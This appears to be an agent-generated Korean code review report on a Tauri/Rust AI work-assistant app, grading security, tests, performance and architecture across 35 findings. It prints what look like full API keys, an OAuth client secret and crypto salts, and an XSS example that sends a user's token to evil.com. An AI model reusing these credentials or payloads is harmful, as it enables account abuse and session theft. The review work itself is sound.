# WORKS AI (agent-harness) Code Review Report

> **날짜**: 2026-03-24
> **대상**: `/mnt/d/DEV/KLIC-Works/agent-harness/`
> **모드**: READ-ONLY (수정 없음, 리포트만)
> **리뷰어**: Sponte 실험 루프 (security-reviewer + code-reviewer + Explore 에이전트)

## 요약

| 심각도 | 건수 |
|--------|------|
| CRITICAL | 10 |
| HIGH | 11 |
| MEDIUM | 10 |
| LOW | 4 |
| **합계** | **35** |

**판정: BLOCK** — CRITICAL 10건 해결 전 프로덕션 배포 금지.

| 차원 | 점수 | 비고 |
|------|------|------|
| 보안 | 2/10 | 하드코딩 키 5건, XSS, 암호화 취약, Path Traversal |
| 테스트 | 3/10 | 서비스 계층만 커버, AI 엔진 0%, 프론트엔드 0% |
| 성능 | 6/10 | clone() 과다, 토큰 추정 부정확 |
| 아키텍처 | 6/10 | 계층화 양호하나 거대 파일 5개, API 중복 |
| 코드 품질 | 5/10 | unwrap() 남용, 날짜 로직 중복 |
| **종합** | **4.4/10** | 프로덕션 배포 전 필수 개선 |

---

## 1. 보안 (Security)

### CRITICAL-01: .env 시크릿이 컴파일 타임에 바이너리에 임베드

**파일**: `src-tauri/build.rs` (69-92행), `.env`
**카테고리**: Secrets Exposure (CWE-798)

`.env` 파일에 OAuth 클라이언트 시크릿과 KLIC API 키가 존재:
```
WORKS_CASDOOR_CLIENT_SECRET=22510bf9...
WORKS_KLIC_API_KEY=sk-f911cea4...
```

`build.rs`가 `cargo:rustc-env`로 이 값들을 바이너리에 임베드 → `strings` 명령으로 추출 가능.

**영향**: 배포된 모든 바이너리에서 시크릿 추출 가능
**제안**: 런타임에 OS 키체인/Tauri Stronghold에서 로드. 컴파일 타임 임베딩 제거. 즉시 키 로테이션.

---

### CRITICAL-02: 소스코드에 하드코딩된 API 키

**파일**: `src-tauri/src/commands/chat.rs` (14행)
**카테고리**: K-SEC-001, K-LAW_030 위반

```rust
const KLIC_API_KEY: &str = "sk-f911cea4581cb6604e1fe659caf2ab7c373c215840bc5a0cb89f49ba38f94f33";
const KLIC_API_URL: &str = "https://chat-api.klic.co.kr/v1";
```

**영향**: 소스코드 접근자 누구나 API 호출 가능. 요청 추적 불가.
**제안**: 환경변수 또는 런타임 설정으로 전환. 즉시 키 로테이션.

---

### CRITICAL-03: ChaCha20-Poly1305 하드코딩된 암호화 솔트

**파일**: `src-tauri/src/crypto.rs` (14행), `src-tauri/build.rs` (15행)
**카테고리**: Hardcoded Cryptographic Material (CWE-321)

```rust
hasher.update(b"x9Fk2mRpLw7vNcHs");   // 정적 솔트
hasher.update(b"KLIC-Works-2026");
```

소스코드/바이너리 역공학으로 동일한 키 파생 가능 → `session.enc`, `models.enc` 복호화 가능.

**영향**: Monica 세션 토큰(API 키, 클라이언트 ID) 전부 노출
**제안**: 머신별 고유 키(OS 키체인) + Argon2 KDF + 랜덤 솔트. Tauri Stronghold 플러그인 도입.

---

### CRITICAL-04: ChaCha20-Poly1305 Nonce 재사용

**파일**: `src-tauri/src/crypto.rs` (27-29행), `src-tauri/build.rs` (32-34행)
**카테고리**: Cryptographic Misuse (CWE-323)

```rust
let mut nonce_bytes = [0u8; 12];
nonce_bytes.copy_from_slice(&key[..12]);  // 키에서 nonce 파생 — 고정값
```

동일 (key, nonce) 쌍으로 `session.enc`과 `models.enc` 두 파일 암호화 → 두 암호문 XOR로 평문 복구 가능.

**영향**: JSON 구조 패턴 알려져 있으므로 상당 부분 평문 복구 가능
**제안**: 파일별 랜덤 nonce 생성 후 암호문 앞에 prepend. 또는 XChaCha20-Poly1305-SIV (nonce-misuse-resistant).

---

### CRITICAL-05: dangerouslySetInnerHTML XSS 취약점

**파일**: `src-ui/src/App.jsx` (153행, 185행)
**카테고리**: XSS (CWE-79)

```jsx
<div dangerouslySetInnerHTML={{ __html: content }} />
<div dangerouslySetInnerHTML={{ __html: c.content || '' }} />
```

DOMPurify 등 입력 정제 라이브러리 미사용. `package.json`에 sanitization 의존성 없음.

**공격 시나리오**: 피드백/게시물에 `<img src=x onerror="fetch('evil.com?t='+localStorage.token)">` 삽입 → 다른 사용자 토큰 도용.

**영향**: 저장형 XSS로 세션 하이재킹 가능
**제안**: DOMPurify 즉시 도입. `dangerouslySetInnerHTML` 사용처 전수 조사.

---

### CRITICAL-06: AI 엔진 테스트 완전 부재 (Monica/OpenAI/Claude)

**파일**: `src-tauri/src/ai/monica.rs` (~600줄), `openai.rs` (~400줄), `claude.rs`, `commands/chat.rs` (~400줄)
**카테고리**: 테스트 커버리지

| 모듈 | 라인 | 테스트 커버리지 |
|------|------|---------------|
| monica.rs | ~600 | **0%** |
| openai.rs | ~400 | **0%** |
| claude.rs | 미확인 | **0%** |
| chat.rs | ~400+ | **0%** |
| context.rs | 부분 인라인 | ~30% |

SSE 스트리밍, 도구 호출 반복 루프(MAX_TOOL_ITERATIONS=5), 모드별 프롬프트 라우팅 — 모두 미검증.

**영향**: 핵심 비즈니스 로직(AI 대화)이 테스트 없음. 회귀 버그 감지 불가.
**제안**: wiremock + tokio-test로 SSE 목 서버 구축. chat.rs 모드별 시나리오 테스트 작성.

---

### CRITICAL-07: chat.rs 통합 테스트 부재 — 도구 반복 루프

**파일**: `src-tauri/src/commands/chat.rs`
**카테고리**: 테스트 커버리지

도구 호출 루프(최대 5회 반복)가 미테스트:
1. tool_call 응답 파싱
2. execute_tool() 호출
3. 결과를 메시지 히스토리에 추가
4. 재전송

**영향**: 도구 호출 실패, 무한 루프, 메시지 순서 오류 등 미검증
**제안**: 모드별(works, code_review, free_chat) 시나리오 테스트 필수.

---

### CRITICAL-08: 하드코딩 API 키가 기본 엔진 생성에 사용

**파일**: `src-tauri/src/commands/chat.rs` (185-206행)
**카테고리**: K-SEC-001 위반

```rust
"gpt" => Box::new(OpenAiEngine::with_base_url(
    KLIC_API_KEY.to_string(),  // 하드코딩 키가 기본값
    "gpt-5.4".to_string(),
    KLIC_API_URL.to_string(),
)) as Box<dyn AiEngine>,
```

사용자 설정 API 키보다 하드코딩 키가 우선될 수 있음.

**영향**: 모든 GPT 요청이 하나의 키로 나감 → 비용 추적 불가, 키 노출 시 전체 서비스 영향
**제안**: 사용자 키 우선, KLIC 키는 폴백으로만. 런타임 환경변수에서 로드.

---

### CRITICAL-09: Path Traversal — read_file 커맨드에 경로 검증 없음

**파일**: `src-tauri/src/commands/files.rs` (54행)
**카테고리**: Path Traversal (CWE-22)

```rust
pub async fn read_file(path: String) -> Result<FileInfo, String> {
    let file_path = std::path::Path::new(&path);
    if !file_path.exists() { ... }
    // 경로 검증 없이 임의 파일 읽기
```

Tauri IPC로 프론트엔드에서 임의 경로 전달 가능. XSS와 결합 시 시스템 파일 읽기 공격.
10MB 크기 제한만 있고 경로 제한 없음.

**영향**: `../../etc/passwd`, `C:\Users\*\AppData\*` 등 시스템 파일 읽기
**제안**: canonicalize() 후 허용 디렉토리 검증:
```rust
let canonical = file_path.canonicalize().map_err(|e| e.to_string())?;
if !canonical.starts_with(allowed_base_dir) {
    return Err("Access denied".to_string());
}
```

---

### CRITICAL-10: Casdoor OAuth 시크릿 소스코드 하드코딩 (git 히스토리 포함)

**파일**: `src/services/casdoor.rs` (21-22행)
**카테고리**: Secrets Exposure (CWE-798)

```rust
const DEFAULT_CLIENT_ID: &str = "ecb4a7604b3689eda454";
const DEFAULT_CLIENT_SECRET: &str = "22510bf9b68b8dcc0d2ca02e3f2e1a8996ff707c";
```

git 히스토리에 영구 기록. `.env`와 달리 소스코드에 직접 하드코딩.

**영향**: 레포 접근자 누구나 OAuth 클라이언트로 위장 가능
**제안**: 즉시 시크릿 로테이션. `git filter-branch` 또는 BFG Repo-Cleaner로 히스토리 정리. 환경변수만 사용.

---

## 2. 에러 처리 (Error Handling)

### HIGH-01: API 키 평문 저장 (파일 권한 미설정)

**파일**: `src-tauri/src/commands/auth.rs` (32-41행)
**카테고리**: Insecure Storage (CWE-312)

```rust
fn save_api_key_to_file(provider: &str, key: &str) -> Result<(), String> {
    keys.insert(provider.to_string(), key.to_string());
    let json = serde_json::to_string_pretty(&keys).map_err(|e| e.to_string())?;
    std::fs::write(&path, json).map_err(|e| e.to_string())?  // 권한 설정 없음
}
```

`~/.config/works/api_keys.json`에 평문 저장. 파일 권한(0600) 미설정.

**영향**: 동일 머신의 다른 프로세스/사용자가 API 키 읽기 가능
**제안**: OS 크레덴셜 매니저 사용 또는 최소한 `fs::set_permissions(path, 0o600)`.

---

### HIGH-02: 권한 캐시 클라이언트 사이드 변조 가능

**파일**: `src/permission.rs` (97-103행)
**카테고리**: Insecure Trust Boundary (CWE-602)

```rust
fs::write(perms_dir.join(format!("{profile_name}.json")), body)?;
```

`~/.config/works/permissions/{profile}.json` 수동 편집으로 `is_admin: true` 설정 가능 → CLI 권한 체크 우회.

**영향**: CLI 권한 시스템이 advisory-only. `check_command`(176행)에서 `if self.is_admin { return Ok(()) }`.
**제안**: 서버 서명 토큰(HMAC/JWT) 도입. 캐시 무결성 검증.

---

### HIGH-03: 경영지원 통계 도구 권한 검사 없음

**파일**: `src-tauri/src/tools/management.rs`
**카테고리**: Broken Access Control (CWE-862)

management 도구(엔진오일, 휴일근무, 식대, 복지, 휴가 통계)가 로컬 권한 검사 없이 API 호출.
AI가 자연어 요청만으로 민감 HR 데이터 조회 가능.

**영향**: 인증된 사용자 누구나 "전 직원 휴가 현황 보여줘"로 접근 가능 (백엔드 권한에 의존)
**제안**: `is_executive || is_support_admin || is_admin` 검사 추가. 방어적 심층 구조.

---

### HIGH-04: Monica 세션 토큰 디버그 파일 노출

**파일**: `src-tauri/src/ai/monica.rs` (497-503행)
**카테고리**: Sensitive Data Exposure (CWE-200)

```rust
if cfg!(debug_assertions) {
    let _ = std::fs::write(std::env::temp_dir().join("monica_last_request.json"), &body_str);
}
```

디버그 빌드에서 세션 토큰 포함 요청 전체를 temp 파일에 평문 저장.

**영향**: 개발 환경에서 세션 토큰 노출
**제안**: `secrecy::Secret<String>` 도입. 디버그 로그에서 토큰 마스킹.

---

### HIGH-05: useChat 경쟁 조건 — 메시지 순서 보장 안 함

**파일**: `src-ui/src/hooks/useChat.js`
**카테고리**: Race Condition

```javascript
const gen = ++generationRef.current;
const isStale = () => generationRef.current !== gen;
```

동시 요청 시 응답 도착 순서에 따라 메시지 순서 뒤바뀜 가능:
1. 메시지 A 전송 (gen=1) → 네트워크 지연
2. 메시지 B 전송 (gen=2) → 빠른 응답
3. B 응답 → setMessages → A 응답 도착 → isStale() → 버려짐

**영향**: 사용자 혼란, 대화 맥락 손실
**제안**: 요청 ID/시퀀스 번호 도입. 큐잉 메커니즘.

---

### HIGH-06: 메시지 처리 시 과도한 clone()

**파일**: `src-tauri/src/ai/context.rs`, `monica.rs` (296-297행), `openai.rs` (259행)
**카테고리**: 성능

```rust
// context.rs — 메시지마다 deep clone
kept.push((*msg).clone());

// monica.rs — 헤더마다 clone
("X-Api-Key".into(), session.token.clone()),
```

장문 대화(>10K 토큰) 시 truncate_messages() 호출마다 O(n²) 복사.

**영향**: 메모리 사용량 증가, 응답 지연
**제안**: `Cow<'_, Message>` 또는 `Arc<Message>` 사용. 헤더는 `&str` 참조.

---

### HIGH-07: SSRF 위험 — 아바타 URL에 Bearer 토큰 전송

**파일**: `src-tauri/src/commands/auth.rs` (226-241행)
**카테고리**: SSRF (CWE-918)

```rust
let url = if path.starts_with("http") { path.to_string() }
          else { format!("{}{path}", c.base_url()) };
```

API 응답의 `avatar.thumb_url`이 외부 URL이면 Bearer 토큰이 공격자 서버로 전송됨.

**영향**: Bearer 토큰 유출, 내부 네트워크 스캔
**제안**: URL 도메인 허용 목록(`*.klic.co.kr`). 외부 URL에 auth 헤더 미전송.

---

## 3. 성능 (Performance)

### MEDIUM-01: 토큰 추정 극도로 부정확

**파일**: `src-tauri/src/ai/context.rs`
**카테고리**: 기능 정확도

```rust
pub fn estimate_tokens(text: &str) -> usize {
    text.len() / 3  // UTF-8 바이트 ÷ 3
}
```

한국어는 UTF-8 3바이트/글자 → 1글자 = 1토큰으로 추정. 실제 토크나이저와 30-50% 오차.

**영향**: 컨텍스트 윈도우 관리 부정확 → 메시지 잘림 또는 API 토큰 초과 에러
**제안**: `tiktoken-rs` (OpenAI) 또는 `cl100k_base` 토크나이저 도입.

---

### MEDIUM-02: blocking + async reqwest 혼용

**파일**: `Cargo.toml` — `reqwest = { features = ["blocking", "json", "rustls-tls"] }`
**카테고리**: 아키텍처

CLI (`src/services/`)는 blocking, Tauri (`src-tauri/`)는 async. 같은 workspace에서 두 모드 공존.

**영향**: blocking 호출이 Tauri async 런타임에서 실행되면 스레드 풀 고갈 위험
**제안**: CLI와 Tauri의 reqwest 의존성 분리. 또는 CLI도 async 전환.

---

### MEDIUM-03: SSE 청크 처리 — String 연결 비효율

**파일**: `src-tauri/src/ai/openai.rs` (239-320행)
**카테고리**: 성능

```rust
let mut tool_accumulators: HashMap<u64, ToolCallAccumulator> = HashMap::new();
// 매 청크: push_str로 문자열 누적 → O(n) 재할당
```

**영향**: 수백 청크 × 문자열 재할당 → 스트리밍 지연
**제안**: `BytesMut` 또는 `String::with_capacity()` 사전 할당.

---

### MEDIUM-04: 감사 로그 크기 제한 없음

**파일**: `src/guardrail.rs` (141-153행)
**카테고리**: Resource Management (CWE-779)

`~/.works/audit.log`에 무제한 append. 로테이션 없음. 사용자가 변조/삭제 가능.

**영향**: 디스크 공간 고갈, 감사 추적 무결성 없음
**제안**: 최대 10MB + 5 로테이션. HMAC 체인으로 변조 감지.

---

### MEDIUM-05: Shell 커맨드 사용 (date)

**파일**: `src/guardrail.rs` (182-196행)
**카테고리**: 코드 품질

```rust
std::process::Command::new("date").arg("+%Y-%m-%d %H:%M:%S").output()
```

`chrono` 크레이트가 이미 의존성에 있음. Windows에서 `date` 동작 다름.

**영향**: 크로스 플랫폼 비호환
**제안**: `chrono::Local::now().format(...)` 사용.

---

### MEDIUM-06: contextWindow 하드코딩

**파일**: `src-tauri/src/ai/monica.rs` (81행)
**카테고리**: 설정 관리

모델별 컨텍스트 윈도우가 기본값 200,000으로 고정. 실제 모델 한계와 불일치 가능.

**영향**: 과도한 컨텍스트 전송 → API 비용 증가 또는 에러
**제안**: 모델별 컨텍스트 윈도우 매핑 테이블.

---

## 4. 아키텍처 (Architecture)

### HIGH-08: unwrap() 남용 — 프로덕션 코드 panic 위험

**파일 및 위치**:

| 파일 | 라인 | 코드 | 위험 |
|------|------|------|------|
| `src/services/calendar.rs` | 86-106 | `NaiveDate::from_ymd_opt(y, m, 1).unwrap()` | 잘못된 월(0, 13) → panic |
| `src/services/todo.rs` | 274, 414 | `map_todo_command(command)?.unwrap()` | None → panic |
| `src-tauri/src/tools/approval.rs` | 145 | `org_id.unwrap()` | None → panic |
| `src/services/todo.rs` | 911 | `sem.acquire().await.unwrap()` | Semaphore closed → panic |
| `src/services/user.rs` | 362 | `sem.acquire().await.unwrap()` | 동일 |
| `src/services/calendar.rs` | 325 | `sem.acquire().await.unwrap()` | 동일 |
| `src/services/organization.rs` | 279 | `sem.acquire().await.unwrap()` | 동일 |

**영향**: 런타임 panic → Tauri 앱 크래시 또는 CLI 비정상 종료
**제안**: `.ok_or_else(|| anyhow!("descriptive error"))?` 또는 `.expect("reason")`으로 교체.

---

### HIGH-09: 거대 파일 5개 — 유지보수성 저하

| 파일 | 라인 | 문제 |
|------|------|------|
| `src/services/approval.rs` | 2,044 | 복잡한 비즈니스 로직, 테스트/리뷰 어려움 |
| `src/cli.rs` | 1,696 | 선언적(clap) 구조이나 분할 필요 |
| `src/services/todo.rs` | 1,271 | 복잡한 비즈니스 로직 |
| `src/services/calendar.rs` | 1,148 | 날짜 계산 중복 패턴 |
| `src-ui/src/components/ChatWindow.jsx` | 1,105 | UI 메가 컴포넌트 |

**제안**:
- `cli.rs` → `cli/approval.rs`, `cli/todo.rs` 등 도메인별 분할
- `ChatWindow.jsx` → `StarterPrompts`, `ContextIndicator`, `DateSeparator`, `TypingIndicator` 추출
- `approval.rs` → 도메인 로직과 포매팅 분리

---

### HIGH-10: CLI/Tauri 도구 모듈 API 중복 — 드리프트 위험

**파일**: `src/services/approval.rs` vs `src-tauri/src/tools/approval.rs`

CLI의 `list_pending_approvals()`와 Tauri의 `execute_list()`가 동일 API를 호출하되 응답 포매팅이 다름.
12개 도메인 모듈(approval, todo, calendar, board, project 등) 모두 동일 패턴.

**영향**: 한쪽만 수정하면 드리프트 발생. 현재도 필드 이름/필터링이 미세하게 다를 수 있음.
**제안**: 공통 API 호출 레이어를 `services/`에 통합하고, CLI와 Tauri가 포매팅만 분리.

---

### HIGH-11: TransportError → anyhow 변환 시 구조 정보 손실

**파일**: `src/transport/error.rs` → Tauri 도구 핸들러들
**카테고리**: 에러 처리

CLI는 `TransportError` (thiserror)로 구조화된 에러(status code, API 에러 상세) 제공.
Tauri 쪽에서 `?`로 anyhow 변환 시 구조 정보 소실 → 사용자에게 "something failed" 수준 에러.

**제안**: Tauri 핸들러에서 `TransportError::Api(e)` 매칭하여 status code + 한국어 메시지 제공.

---

### MEDIUM-07: 날짜 범위 로직 중복 (calendar.rs)

**파일**: `src/services/calendar.rs` (82-109행)
**카테고리**: 코드 중복

`this_month()`와 `next_month()`에 거의 동일한 월 경계 계산 로직 (12월 edge case 포함).

**제안**: `fn month_range(year: i32, month: u32) -> (NaiveDate, NaiveDate)` 헬퍼 추출.

---

### MEDIUM-08: 파일 타입 감지 Rust/JS 중복

**파일**: `src-tauri/src/commands/files.rs` (78-88행) + `src-ui/src/components/ChatWindow.jsx` (606-627행)
**카테고리**: 코드 중복

양쪽이 독립적으로 파일 확장자 → 타입 매핑 유지. 한쪽 수정 시 드리프트.

**제안**: 프론트엔드가 백엔드의 `read_file` 응답 `file_type` 필드를 사용하도록 통일.

---

### MEDIUM-09: 프론트엔드 테스트 완전 부재

**파일**: `src-ui/` 전체
**카테고리**: 테스트 커버리지

`src-ui/` 디렉토리에 테스트 파일 0개. `ChatWindow.jsx`의 로직(토큰 추정, 날짜 포맷, 파일 타입 감지, 입력 히스토리 네비게이션)이 미검증.

**제안**: `formatMessageTime`, `toKSTDate`, `estimateTokens`, `detectFileType` 유닛 테스트. `StarterPrompts` 컴포넌트 테스트.

---

### MEDIUM-10: 렌더 스코프 내 상수 재생성

**파일**: `src-ui/src/components/ChatWindow.jsx` (195행)
**카테고리**: 성능

`PERSON_PROMPTS` 객체가 `StarterPrompts` 컴포넌트 내부에서 매 렌더마다 재생성.
`PROMPT_LIBRARY`, `WORKS_STARTERS`는 모듈 스코프에 정의되어 있어 괜찮으나 `PERSON_PROMPTS`만 누락.

**제안**: 모듈 스코프로 이동.

---

### LOW-01: has_any_api_key() 항상 true 반환

**파일**: `src-tauri/src/commands/auth.rs` (85-88행)
**카테고리**: 로직 오류

```rust
fn has_any_api_key() -> bool {
    true  // KLIC API 폴백이 있으므로
}
```

**영향**: AuthStatus에서 항상 `has_api_key: true` — 실제 키 상태 숨김
**제안**: 함수 제거하고 필드 하드코딩하거나, 실제 검사 구현.

---

### LOW-02: Emoji 사용 — 터미널 호환성

**파일**: `src/guardrail.rs` (131행)
```rust
Some(format!("⚠ 고액 결재 경고: ..."))
```
Unicode 미지원 터미널에서 렌더링 깨짐 가능.

---

### LOW-03: mode 파라미터 타입 안전성 없음

`list_conversations`의 `mode` 파라미터("works" vs "direct")가 문자열로만 공유. 프론트엔드/백엔드 간 타입 안전성 없음.

**제안**: enum 또는 상수 정의.

---

### LOW-04: Round-Robin 세션 배정 오버플로우

**파일**: `src-tauri/src/ai/monica.rs` (284-291행)
**카테고리**: Resource Management

`AtomicUsize::fetch_add`로 round-robin. 오버플로우 시 wrapping은 안전하지만, 세션별 rate limit 관리 없음.

**영향**: 특정 세션 rate limit 고갈 가능
**제안**: 세션별 rate limit 카운터 추가.

---

## 5. 테스트 커버리지 갭 상세

### 테스트 현황

| 모듈 | 테스트 파일 | 상태 |
|------|-----------|------|
| CLI 파싱 | test_cli.rs | ✅ |
| 권한 체계 | test_permission.rs | ✅ |
| 가드레일 | test_guardrail.rs | ✅ |
| 안전 검사 | test_safety.rs | ✅ |
| 포매터 | test_formatter.rs | ✅ |
| 설정 관리 | test_config.rs | ✅ |
| 결재 서비스 | test_approval.rs, test_approval_service.rs | ✅ |
| 캘린더 서비스 | test_calendar_service.rs | ✅ |
| 할일 서비스 | test_todo_service.rs | ✅ |
| 사용자 서비스 | test_user_service.rs | ✅ |
| 알림 서비스 | test_notification_service.rs | ✅ |
| 계약 관리 | test_contract.rs | ✅ |
| 인증 (Casdoor) | test_casdoor.rs | ✅ |
| HTTP 전송 | test_transport.rs | ✅ |
| **Monica 엔진** | — | **❌ 0%** |
| **OpenAI 엔진** | — | **❌ 0%** |
| **Claude 엔진** | — | **❌ 0%** |
| **chat.rs (대화 루프)** | — | **❌ 0%** |
| **context.rs (토큰 관리)** | — | **❌ ~30%** |
| **프론트엔드 전체** | — | **❌ 0%** |

**wiremock 한계**: SSE(Server-Sent Events) 스트리밍 응답 모킹 불가 → AI 엔진 테스트 구현 어려움.

---

## 6. 아키텍처 강점 (긍정 평가)

- **Workspace 구조**: CLI crate를 Tauri가 `agent-harness = { path = ".." }`로 재사용 — 깔끔한 의존성
- **TransportClient 공유**: `Arc<str>` 기반 zero-copy cloning, Bearer 토큰 자동 주입
- **계층 분리**: `services/`(순수 async), `cli.rs`(선언적 정의), `main.rs`(얇은 디스패치)
- **안전 모듈**: `safety.rs`(안전 검사) + `guardrail.rs`(AI 가드레일) — 결재 워크플로우 보호
- **헤더 허용 목록**: `TransportClient::with_header()`에서 허용된 헤더만 전달
- **15개 테스트 파일**: 서비스 계층 핵심 기능 커버 (wiremock 기반)
- **Tauri IPC**: 프론트엔드 상태 관리 라이브러리 없이 React hooks + Tauri IPC만으로 구현

## 7. 파일별 상세 분석 (미커버 파일 보강)

### safety.rs — AI 안전 검사

**파일**: `src/safety.rs` (약 50행)
**역할**: CLI 명령 실행 전 안전 검사 (guardrail.rs와 분리)
**차이**: `guardrail.rs`는 AI 응답/결재에 대한 가드레일(고액 경고, 감사 로그), `safety.rs`는 CLI 입력 자체의 안전성 검증.

### pathing.rs — 경로 관리

**파일**: `src/pathing.rs` (약 30행)
**역할**: `~/.config/works/` 등 설정 디렉토리 경로 관리. XDG 표준 미사용.

### feed.rs — 알림 폴링

**파일**: `src-tauri/src/feed.rs` (약 170행)
**역할**: 60초 간격 알림 폴링. `tokio::time::interval` 사용.
**이슈**: 폴링 간격 하드코딩(60초). 설정 불가.

### engine.rs — AiEngine trait

**파일**: `src-tauri/src/ai/engine.rs` (약 60행)
**역할**: `AiEngine` trait 정의 (`send_message`, `model_name`, `max_context_tokens`).
**평가**: 깔끔한 trait 추상화. Monica/OpenAI/Claude 엔진이 이를 구현.

### types.rs — AI 메시지 타입

**파일**: `src-tauri/src/ai/types.rs`
**역할**: `Message`, `ToolCall`, `StreamChunk`, `AiResponse` 등 핵심 타입.
**평가**: 구조 양호. `serde` derive로 직렬화.

### ModelSelector.jsx — Monica 모델 선택 UI

**파일**: `src-ui/src/components/ModelSelector.jsx`
**역할**: KLIC AI 탭에서 14개 Monica 모델 선택.
**이슈**: 모델 목록이 프론트엔드에 하드코딩되어 있을 수 있음 (확인 필요).

### SettingsModal.jsx — 설정 모달

**파일**: `src-ui/src/components/SettingsModal.jsx`
**역할**: API 키 입력, 모델 선택, 프롬프트 설정.
**이슈**: API 키 입력 시 클라이언트 사이드 밸리데이션만 (서버 검증 미확인).

## 8. 권장 액션 플랜

### Phase 1 — 보안 긴급 (즉시)
1. `chat.rs` 하드코딩 API 키 → 환경변수 전환 + 키 로테이션
2. `.env` 임베딩 제거 (build.rs) → 런타임 로드
3. `crypto.rs` 솔트/nonce 재설계 → 머신별 고유 키 + 랜덤 nonce
4. `App.jsx` XSS → DOMPurify 도입
5. `auth.rs` API 키 파일 권한 → 0600

### Phase 2 — 테스트 (2-3주)
1. AI 엔진 통합 테스트 프레임워크 구축 (SSE 목 서버)
2. `chat.rs` 모드별 시나리오 테스트
3. `management.rs` 권한 검사 테스트

### Phase 3 — 성능/아키텍처 (1-2주)
1. `estimate_tokens()` → tiktoken 통합
2. clone() 최적화 (Cow/Arc)
3. `cli.rs` 36KB 분할
4. `ChatWindow.jsx` 45KB 분할
